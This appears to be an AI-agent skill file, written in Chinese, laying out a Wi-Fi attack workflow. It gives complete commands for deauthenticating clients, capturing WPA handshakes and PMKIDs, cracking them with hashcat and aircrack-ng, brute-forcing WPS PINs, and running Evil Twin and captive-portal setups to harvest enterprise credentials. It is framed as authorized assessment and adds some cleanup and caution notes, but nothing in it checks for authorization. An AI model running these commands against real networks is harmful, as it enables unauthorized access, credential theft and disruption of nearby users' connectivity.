---
name: fusion-wifi-handshake
description: Wi-Fi 安全评估与握手工作流：监听模式、网卡选择、AP/客户端侦察、WPA/WPA2 四次握手抓取、PMKID 捕获、hcxtools 转换、hashcat/aircrack 离线破解、WPS、WPA3/SAE、WPA-Enterprise 与 Evil Twin。含完整 Linux/Windows 命令、验证和恢复步骤。
---

# Wi-Fi 握手与无线评估工作流

产物：目标 BSSID/信道/加密类型、捕获文件、握手校验证据、hash 文件（`.hc22000`）、破解命令与结果、WPA3/WPS/Enterprise 结论、恢复网卡和清理记录。

先确认评估用网卡支持监听和注入（常见 Atheros/MediaTek/Realtek 外置网卡；Windows 首选兼容的 Kali 可识别 USB 网卡或直接使用 Kali/WSL 的 USB 直通）。虚拟机需要把 USB Wi-Fi 网卡直通给 Kali，不要用虚拟机虚拟网卡。

## 1. 环境与接口

```bash
sudo apt-get update
sudo apt-get install -y aircrack-ng hcxtools hcxdumptool hashcat tshark wireshark iw wireless-tools mdk4 reaver bully
sudo airmon-ng check kill
iw dev
sudo airmon-ng start wlan0
iw dev
```

Windows 流程通常通过 Kali WSL + USB 直通或独立 Kali 机器完成。Kali WSL 图形/网络/USB 需要 `usbipd-win` 绑定设备并直通；确认 `iw dev` 能看到 wlan0。

## 2. 侦察

```bash
sudo airodump-ng wlan0mon
sudo airodump-ng --band abg wlan0mon
sudo iw dev wlan0mon scan | grep -E "BSS|ESSID|DS Parameter|RSN|WPA|Authentication"
```

记录目标：

- `BSSID`、`channel`、`ESSID`、`Privacy`/`Authentication`、`WPS` 标志、是否 `PMF required`；
- 是否有客户端关联（`STATION` 列表和信号强度）。优先选有数据流量的网络以捕获握手或 PMKID。
- 检查 `iw list` 的 channel、interface combination、supported modes（AP/monitor）。

针对单个目标固定信道：

```bash
sudo airodump-ng -c 6 --bssid AA:BB:CC:DD:EE:FF -w wpa_capture wlan0mon
```

## 3. 抓取 WPA/WPA2 四次握手

1. 保持目标 BSSID/信道下的 `airodump-ng` 捕获。
2. 等待客户端重连，或做一次定向 deauth 触发重连：
   ```bash
   sudo aireplay-ng --deauth 3 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon
   ```
   没有客户端时优先改抓 PMKID；不要长时间广播 deauth 干扰周围网络。
3. 出现 `WPA handshake: AA:BB:...` 即成功；将 `.cap` 转为 hashcat 格式：
   ```bash
   hcxpcapngtool -o wpa.hc22000 wpa_capture-01.cap
   wc -l wpa.hc22000
   ```
4. 校验握手完整性：`aircrack-ng wpa_capture-01.cap -b AA:BB:CC:DD:EE:FF -w /usr/share/wordlists/rockyou.txt`（短字典仅用于验证）；或查看 hashcat 输出里的 message pair。
5. 有多个 AP 时用 `-E ESSID` 过滤；抓包中应包含该 BSSID 的 4 帧 EAPOL 消息，且 nonce 不重复。

## 4. PMKID 捕获（无需客户端）

```bash
sudo hcxdumptool -i wlan0mon -w pmkid.pcapng --enable_status=1
# 或使用兼容写法：-o pmkid.pcapng
hcxpcapngtool -o pmkid.hc22000 pmkid.pcapng
```

如果哈希为空：确认网卡/驱动支持、目标未禁用 PMKID、信道正确、扫描时间足够；尝试 `--rds=1` 等参数前先读本机 `hcxdumptool --help`。PMKID 文件也可以直接由 hashcat 读取（`-m 22000`）。

## 5. 离线破解

```bash
hashcat -m 22000 wpa.hc22000 /usr/share/wordlists/rockyou.txt -O
hashcat -m 22000 wpa.hc22000 wordlist.txt -r rules/best64.rule
hashcat -m 22000 wpa.hc22000 -a 3 '?d?d?d?d?d?d?d?d' --increment
hashcat -m 22000 wpa.hc22000 --show
```

- 旧格式：`-m 2500` 为 WPA-EAPOL-PBKDF2，`-m 16800` 为 PMKID；现代 hcxtools 统一用 `22000`。
- 无线握手是 PBKDF2-HMAC-SHA1 + 两次 HMAC；GPU 加速收益明显。
- 常见字典来源：项目自带词表、用户提供的字典、已公开的合规字典文件；按语言/SSID/公司线索生成候选词。
- 记录 speed、ETA、已跑规则、设备/驱动，避免重复劳动。

## 6. WPS 评估

```bash
sudo wash -i wlan0mon
sudo reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv -K 1
sudo bully -b AA:BB:CC:DD:EE:FF -i wlan0mon -d
```

- 先确认 AP 实际开启 WPS 且未锁定；现代路由器常禁用或限制 WPS。
- Pixie Dust：`reaver -K 1` 或 `bully` 的 pixie 模式依赖芯片组；离线恢复 PIN 后得到 PSK。
- WPS 锁定需等待或放弃；记录失败原因。
- WPS 暴力尝试有速率/锁定限制，先在实验环境验证工具版本。

## 7. WPA3 / SAE / 802.11w

- 先用 `iw dev wlan0mon scan` 查看 `RSN`、`SAE`、`PMF required`。
- 纯 WPA3-SAE：四次握手不再直接暴露可离线破解的 PSK 哈希；评估重点改为 SAE 侧信道、降级/过渡模式、企业模式或配置缺陷。不要把它当作 WPA2 握手处理。
- WPA2/WPA3 transition：客户端可能仍走 WPA2；用 Beacon/Probe 里的 RSN 能力判断。
- Dragonblood 类问题依赖具体版本/实现；工具和验证脚本需按目标 AP 硬件/固件选择，报告里注明版本证据。
- 802.11w（PMF）：广播 deauth 可能被保护；定向帧/客户端行为需单独测试。

## 8. WPA-Enterprise（802.1X/EAP）

1. 扫描确认 `WPA2-Enterprise`、`WPA3-Enterprise`、EAP 类型线索（PEAP/MSCHAPv2、EAP-TLS、TTLS）。
2. 建立 Evil Twin：
   - `hostapd-mana`、`eaphammer`、`hostapd-wpe` 等（按可用版本选用）；
   - 伪造相同 ESSID，配置 RADIUS；
   - 观察客户端是否校验证书、是否泄露身份/域/用户名。
3. 捕获 EAP 握手后离线处理：
   - MSCHAPv2 challenge-response 用 `asleap`/hashcat（模式随工具版本）；
   - 证书校验缺失或仅校验 CA 时，客户端可能直接连接假 AP；
   - EAP-TLS 不做凭据猜测，重点检查证书主题/私钥保护和客户端配置。
4. 报告区分：仅捕获身份（identity）、获得 challenge-response、恢复可用口令、获得域凭据。
5. 完成后关闭 hostapd/radius 临时服务，移除证书与配置备份。

## 9. Evil Twin / Captive Portal

- 工具：`hostapd-mana`、`dnsmasq`、`iptables` 重定向、`wifiphisher`、`eaphammer`；Windows 可用兼容的 USB 网卡配合虚拟机。
- 流程：先在新接口建立 AP（独立虚拟接口或第二网卡），配置 DHCP/DNS，将门户 HTTP/HTTPS 重定向到实验页，观察客户端探测/关联行为。
- 证书：HTTPS 门户需生成受测试客户端信任的证书；无法部署受信证书时记录客户端行为，不要伪造不存在的结果。
- 注意：不要把测试 AP 接到生产网络造成广播风暴；SSID 冲突时先记录信道和 BSSID，结束后恢复接口和 `dnsmasq` 配置。

## 10. 验证与恢复

```bash
# 校验 hash 文件可读
hashcat -m 22000 wpa.hc22000 --show
# 校验捕获
tshark -r wpa_capture-01.cap -Y "eapol" -T fields -e frame.number -e wlan.bssid -e eapol.type
# 恢复网卡
sudo airmon-ng stop wlan0mon
sudo systemctl restart NetworkManager
iw dev
```

交付清单：

```text
evidence/
  recon.txt            # airodump / scan 输出，含 BSSID/信道/密码类型
  wpa_capture.cap
  wpa.hc22000
  pmkid.hc22000
  hashcat-session.log
  crack-result.txt
  enterprise/          # 若适用：EAP 类型、证书校验、捕获字段
```

报告包含：目标 BSSID/信道/加密、握手或 PMKID 类型、字典/规则与耗时、成功/失败状态、WPS 是否开启、PMF/WPA3 结论、Enterprise 身份与凭据边界、网卡/驱动、清理结果。

参考：Aircrack-ng 文档、hcxtools/hcxdumptool、hashcat wiki、Wireshark 802.11 解密、随包 `wifi-wireless` 的无线实验规则与模块化流程。
